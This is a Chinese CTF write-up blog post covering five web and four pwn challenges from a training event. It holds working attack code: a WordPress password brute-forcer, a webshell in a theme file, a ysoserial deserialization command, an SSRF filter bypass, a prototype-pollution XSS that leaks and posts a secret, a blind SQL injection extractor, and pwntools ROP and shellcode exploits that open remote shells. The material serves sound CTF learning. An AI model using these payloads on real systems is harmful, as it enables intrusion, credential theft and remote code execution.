---
title: "Week 3 · Web / Pwn"
date: "2026-10-23 13:07:38"
categories:
  - Spark CTF
tags:
  - CTF
  - Writeup
description: "Web 5 题（qingshu 的博客、Rhine Lab 等）· Pwn 4 题（Shellcode;Gate 等）。"
cover: "/img/cover/week3.svg"
---

## Web

### qingshu 的博客
1. 收集信息
   首先这是一个wordpress为基础的博客，后续攻击基本在这一基础上展开
   ![](/spark-ctf/images/2026-10-23-13-13-33.png)
   首页提示我们要爆破
2. 访问默认路由获取用户
   ![](/spark-ctf/images/2026-10-23-13-16-07.png)
   管理员是qingshu
3. 爆破密码
   ![](/spark-ctf/images/2026-10-23-15-33-05.png)
   脚本如下

   ```Python
   import io
   import time
   import threading
   from concurrent.futures import ThreadPoolExecutor, as_completed

   import requests

   URL = "http://0.0.0.0/wp-login.php"
   BASE = "http://0.0.0.0"
   USER = "qingshu"
   DICT = r"E:\CTF\rockyou_top2000.txt"
   THREADS = 8

   HEADERS = {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36",
    "Content-Type": "application/x-www-form-urlencoded",
    "Cookie": "wordpress_test_cookie=WP Cookie check",
   }

   def make_body(pwd):
    return "log=%s&pwd=%s&wp-submit=Log In&redirect_to=%s/wp-admin/&testcookie=1" % (
        USER, requests.utils.quote(pwd), BASE
    )

   def load_dict(path):
    for enc in ("utf-8", "gbk", "latin-1"):
        try:
            with io.open(path, "r", encoding=enc, errors="ignore") as f:
                lines = [ln.strip() for ln in f if ln.strip()]
            if lines:
                return lines
        except Exception:
            continue
    return []

   def main():
    pwd_list = load_dict(DICT)
    if not pwd_list:
        print("[-] 字典为空或无法读取:", DICT)
        return

    print("[*] 目标   :", URL)
    print("[*] 用户名 :", USER)
    print("[*] 字典   :", DICT, "(%d 条)" % len(pwd_list))
    print("[*] 并发   :", THREADS)

    sess = requests.Session()
    sess.headers.update(HEADERS)

    found = []
    lock = threading.Lock()
    done = 0
    t0 = time.time()

    def worker(pwd):
        nonlocal done
        try:
            r = sess.post(URL, data=make_body(pwd), allow_redirects=False, timeout=10)
            hit = r.status_code == 302 and "wp-admin" in (r.headers.get("Location") or "")
            with lock:
                done += 1
                if hit:
                    found.append((pwd, r.status_code, len(r.content), r.headers.get("Location", "")))
        except Exception:
            with lock:
                done += 1
            return
        with lock:
            if done % 100 == 0 or done == len(pwd_list):
                el = time.time() - t0
                print("[*] %d/%d (%.1f req/s)" % (done, len(pwd_list), done / el if el else 0), flush=True)

    with ThreadPoolExecutor(max_workers=THREADS) as ex:
        futs = [ex.submit(worker, p) for p in pwd_list]
        for f in as_completed(futs):
            f.result()
            if found:
                ex.shutdown(cancel_futures=True)
                break

    if found:
        pwd, code, ln, loc = found[0]
        print("\n[+] 命中! 密码: %s | status=%d | length=%d | Location: %s" % (pwd, code, ln, loc))
        print("[+] 登录地址: %s/wp-login.php  用户名: %s  密码: %s" % (BASE, USER, pwd))
    else:
        print("\n[-] 未命中")

   if __name__ == "__main__":
    main()
   ```
   因为不可复用，以后还得重写
3. 登录改404
   去到主题文件编辑器那里编辑404页
   写入一句话木马
   ![](/spark-ctf/images/2026-10-23-15-43-34.png)
4. 直接fetch拿flag
   ![](/spark-ctf/images/2026-10-23-15-59-00.png)

### 小雷的 vibe coding 之旅 (3)
1. 审计代码
   题目给了源代码，进入网站，提示也很明显，CC链和密保找回明示解题路径
2. 进入admin
   先随便注册一个账号![](/spark-ctf/images/2026-10-24-00-20-39.png)
   （不是想展示小雷是我宠物的意思）
   然后点找回密码，把url里面的账号改成admin，然后就能重置admin的密码了
3. RCE
   利用在这个版本Java反序列化会RCE的特点，用ysoserial生成对应的.ser文件（注意ysoserial不是在shell执行，不能使用shell语法，重定向这些全部失败）

   ```
   "C:\Program Files\Eclipse Adoptium\jdk-0.0.0.0-hotspot\bin\java.exe" -jar ysoserial-all.jar CommonsCollections6 "find / -maxdepth 3 -name "flag*" -fprint /app/static/out.txt" > payload.ser
   ```
   访问out.txt，得到
   ![](/spark-ctf/images/2026-10-24-10-55-07.png)
   再cp出来，继续访问即可
   ![](/spark-ctf/images/2026-10-24-10-56-58.png)

### 还有谁想当管理员-next
1. 看题目
   显然，这是想让我们访问内网咯（不过要绕过waf），http://0x7f000001:8087/失败，127.x、0、0.0.0.0、localhost都不行，http://[::1]/8087成功
2. 拿flag
   ![](/spark-ctf/images/2026-10-26-19-59-58.png)

### FLAG 怪盗团·三
1. 审计代码
   可以发现/api/room/secret-playlist没有鉴权，直接返回答案，然后mergeParams() 将 URL 查询参数按 [ 拆键递归写入对象，存在java原型链污染漏洞（即利用一些对象的祖宗干坏事）
2. 入侵
   /report里面输入地址

   ```
   http://0.0.0.0/ktv/?__proto__[customHtml]=<img src=x onerror="fetch('/api/room/secret-playlist').then(r=>r.text()).then(t=>fetch('/api/danmu/send',{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({sender:'hhhh',text:t})}))">
   ```
   然后自动跳转到/ktv，拿到flag
   ![](/spark-ctf/images/2026-10-29-16-25-37.png)

### Rhine Lab
1. 读题目
   档案6里面明示过滤了空白字符，引号，注释，information_schema，union等，那就只能采取次要方案。并且这里提醒了是考sql注入。
2. 探测
   传id=1+1，也能检索到档案库X-002，因此存在注入，是直接拼接的。绕过的话，用mySQL.innodb_table_stats,hex字面量，performance_schema.events_statements_symmary_by_digest,接下里就是布尔盲注脚本的事了
3. 写脚本

   ```Python
   import re
   import requests

   BASE = "http://0.0.0.0/api/archives"
   MARKER = "X-001"          
   MAX_HEX_LEN = 200000    

   def probe(condition: str, retries: int = 3) -> bool:
    payload = f"IF(id=1,IF({condition},1,-1),-1)"
    for _ in range(retries):
        try:
            r = requests.get(BASE, params={"id": payload}, timeout=10)
            if r.status_code == 200:
                return MARKER in r.text
        except requests.RequestException:
            pass
    return False

   def hexify(sql: str) -> str:
    return re.sub(r"'([^']*)'",
                  lambda m: "0x" + m.group(1).encode("utf-8").hex(),
                  sql)

   def blind_len(expr: str) -> int:
    if not probe(f"LENGTH(HEX(({expr})))>=1"):
        return 0
    hi = 2
    while hi < MAX_HEX_LEN and probe(f"LENGTH(HEX(({expr})))>={hi}"):
        hi *= 2
    lo = hi // 2
    while lo < hi:
        mid = (lo + hi + 1) // 2
        if probe(f"LENGTH(HEX(({expr})))>={mid}"):
            lo = mid
        else:
            hi = mid - 1
    return lo

   def blind_hex_char(expr: str, pos: int) -> int:
    lo, hi = 0, 255
    while lo < hi:
        mid = (lo + hi + 1) // 2
        if probe(f"ORD(MID(HEX(({expr})),{pos},1))>={mid}"):
            lo = mid
        else:
            hi = mid - 1
    return lo

   def blind_str(expr: str) -> str:
    n = blind_len(expr)
    if n == 0:
        return ""         
    hexs = "".join(chr(blind_hex_char(expr, i)) for i in range(1, n + 1))
    raw = bytes.fromhex(hexs)
    try:
        return raw.decode("utf-8")
    except UnicodeDecodeError:
        return raw.decode("latin-1")

   def main() -> None:
    print("Rhine Lab 布尔盲注查询器")
    print(f"靶机: {BASE}")
    print("自检中...")
    ok_t = probe("1=1")
    ok_f = probe("1=2")
    print(f"  真值判定: {'OK' if ok_t else 'FAIL'}, "
          f"假值判定: {'OK' if not ok_f else 'FAIL'}")
    if not (ok_t and not ok_f):
        print("自检失败: 端口可能已变化或靶机不可达, 请修改 BASE 后重试")
        return
    print("就绪。输入无空格 MySQL 表达式(单引号字符串自动转 HEX), quit 退出")
    while True:
        try:
            line = input("SQL> ").strip()
        except (EOFError, KeyboardInterrupt):
            print()
            break
        if not line:
            continue
        if line.lower() in ("quit", "exit", "q"):
            break
        expr = hexify(line)
        print("  盲注提取中...")
        try:
            print("=>", blind_str(expr))
        except Exception as e:
            print("  错误:", e)

   if __name__ == "__main__":
    main()
   ```
   上述代码的查询语句外层嵌套其实可以不要，但既然写了就这样了
4. 注入
   ![](/spark-ctf/images/2026-11-01-17-01-45.png)
   可行。
   尝试
   (SELECT(table_name)FROM(mysql.innodb_table_stats)LIMIT(1))
   不行。limit后面不接受括号
   (SELECT(GROUP_CONCAT(database_name))FROM(mysql.innodb_table_stats))
   出来了！archive,flag,mysql,sys
   (SELECT(GROUP_CONCAT(table_name))FROM(mysql.innodb_table_stats)WHERE(database_name)=0x666c6167)
   依旧
   mysql.innodb_table_stats里面只有database_name, table_name, index_name, last_update, stat_name, stat_value, sample_size, stat_description，查不到列，于是找建表语句
   (SELECT(MIN(DIGEST_TEXT))FROM(performance_schema.events_statements_summary_by_digest)WHERE(INSTR(DIGEST_TEXT,0x34214039)>0))
   得到
   CREATE TABLE IF NOT EXISTS `flag` . `4!@9` ( `id` INTEGER PRIMARY KEY AUTO_INCREMENT , `f149` VARCHARACTER (?) , KEY `k149` ( `f149` ) ) ENGINE = `InnoDB` DEFAULT CHARSET = `utf8mb4` COLLATE = `utf8mb4_general_ci`
   列名就是f149
   (SELECT(f149)FROM(`flag`.`4!@9`))
   拿到flag
   flag{REDACTED}

## Pwn

### calc...不对，这不是2025年
1. 反编译
   可以发现是一个计算器类的，其中的edit里面调用的read_decimal没有验证输入的数字的边界，可以越界修改，存在oob
2. ropgadget
   ![](/spark-ctf/images/2026-11-01-20-42-15.png)
   ![](/spark-ctf/images/2026-11-01-21-10-11.png)
   工具齐全
3. 开始铺垫

   ```Python
   from pwn import *

   HOST, PORT = "0.0.0.0",44250

   POP_RAX   = 0x401447
   POP_RDI   = 0x40144c
   POP_RSI   = 0x401451
   POP_RDX   = 0x401456
   SYSCALL   = 0x40145b
   BINSH     = 0x402010
   SYS_EXECVE = 59

   def menu(p, choice):
    p.sendlineafter(b"> ", str(choice).encode())

   def edit(p, idx, val):
    menu(p, 1)
    p.sendlineafter(b"index: ", str(idx).encode())
    p.sendlineafter(b"value (hex): ", hex(val).encode())
    p.recvuntil(b"updated")

   def main():
    p = remote(HOST, PORT)
    edit(p, 9,  POP_RAX)         
    edit(p, 10, SYS_EXECVE)       
    edit(p, 11, POP_RDI)          
    edit(p, 12, BINSH)            
    edit(p, 13, POP_RSI)        
    edit(p, 14, 0)           
    edit(p, 15, POP_RDX)          
    edit(p, 16, 0)               
    edit(p, 17, SYSCALL)          

    menu(p, 7)                    
    p.recvuntil(b"bye")
    p.interactive()

   if __name__ == "__main__":
    main()
   ```
   运行拿到flag

### Call My Name
1. 反汇编
   ida反汇编，显然漏洞出现在take_message函数，里面的read存在栈溢出，但关键点是只给了24字节的空间，所以还要先考虑怎么扩大能写入的空间
2. 扩大读入空间
   已知参数存放顺序为rdi，rsi，rdx，rcx，r8，r9，现在已经有rdi=0，缓冲区地址也有了，那只要改rdx就可以改变读取长度，刚好查到有gadget：pop rdx；ret，那就可以改变读取长度，跳出这个限制
3. 构造rop链
   注意到有一个可写入区域nameplate，那直接往里面写/bin/sh，还是用read那一套

   ```Python
   from pwn import *

   POP_RDI     = 0x401250
   POP_RSI     = 0x401252
   POP_RDX     = 0x401254
   READ_PLT    = 0x401090
   CALL_SYSTEM = 0x401142
   NAMEPLATE   = 0x4040a0

   payload1 = b'A'*88 + p64(POP_RDX) + p64(0x100) + p64(READ_PLT)

   rop  = p64(POP_RSI) + p64(NAMEPLATE)
   rop += p64(POP_RDX) + p64(8)
   rop += p64(READ_PLT)
   rop += p64(POP_RDI) + p64(NAMEPLATE)
   rop += p64(CALL_SYSTEM)
   payload2 = b'B'*112 + rop + b'B'*(0x100-112-len(rop))

   p = remote("0.0.0.0",27453)

   p.send(payload1); sleep(0.2)
   p.send(payload2); sleep(0.2)
   p.send(b'/bin/sh\x00'); sleep(0.2)
   p.interactive()
   ```
   cat /flag拿到flag

### Shellcode;Gate
1. 反汇编读题
   这是一道很精细的题目。首先他只给了15个字节的可执行缓冲区，clean函数返回的时候还只是返回到第8个字节。那么我们就只有7个字节可以用来执行，前8个字节用来写入后门
2. 编写代码
   我们需要调用syscall来拿到shell，好消息是它自己把寄存器都清空了，除了r15（也就是存放了buf地址的寄存器），所以可以放/bin/sh\x00。（一定要有终止），后面就正常传参，不过为了节省字节只能用al，而不是rax（还好已经被清零过了）

   ```Python
   from pwn import *

   context.arch = "amd64"
   context.log_level = "info"

   PAYLOAD = b"/bin/sh\x00" + asm("mov rdi, r15; mov al, 0x3b; syscall")

   p = remote('example.com',41099)
   p.recvuntil(b"Submit your shellcode:", timeout=5)
   p.send(PAYLOAD)
   p.interactive()
   ```
   这样就能拿到shell了！cat /flag
   ![](/spark-ctf/images/2026-11-07-21-49-36.png)

### 根本没有这种ELF
1. 读题
   这道题它里面存在异或，所以会有指令我们看不到，此时可以用gdb来调试。（手写elf，nb）
   ![](/spark-ctf/images/2026-11-08-16-50-50.png)
   ![](/spark-ctf/images/2026-11-08-16-54-26.png)
   同时发现还有/bin/sh字符串，那美剧可以利用栈溢出漏洞了
2. 写脚本

   ```Python
   from pwn import *

   p = remote('example.com',47846)

   payload = b'A' * 0x30
   payload += p64(0x40000a)   # pop rdi; ret
   payload += p64(0x400125)   # "/bin/sh"
   payload += p64(0x400123)   # pop rax; ret
   payload += p64(59)         # execve
   payload += p64(0x400030)   # syscall; ret

   p.send(payload)
   p.interactive()
   ```
   cat /flag拿到flag
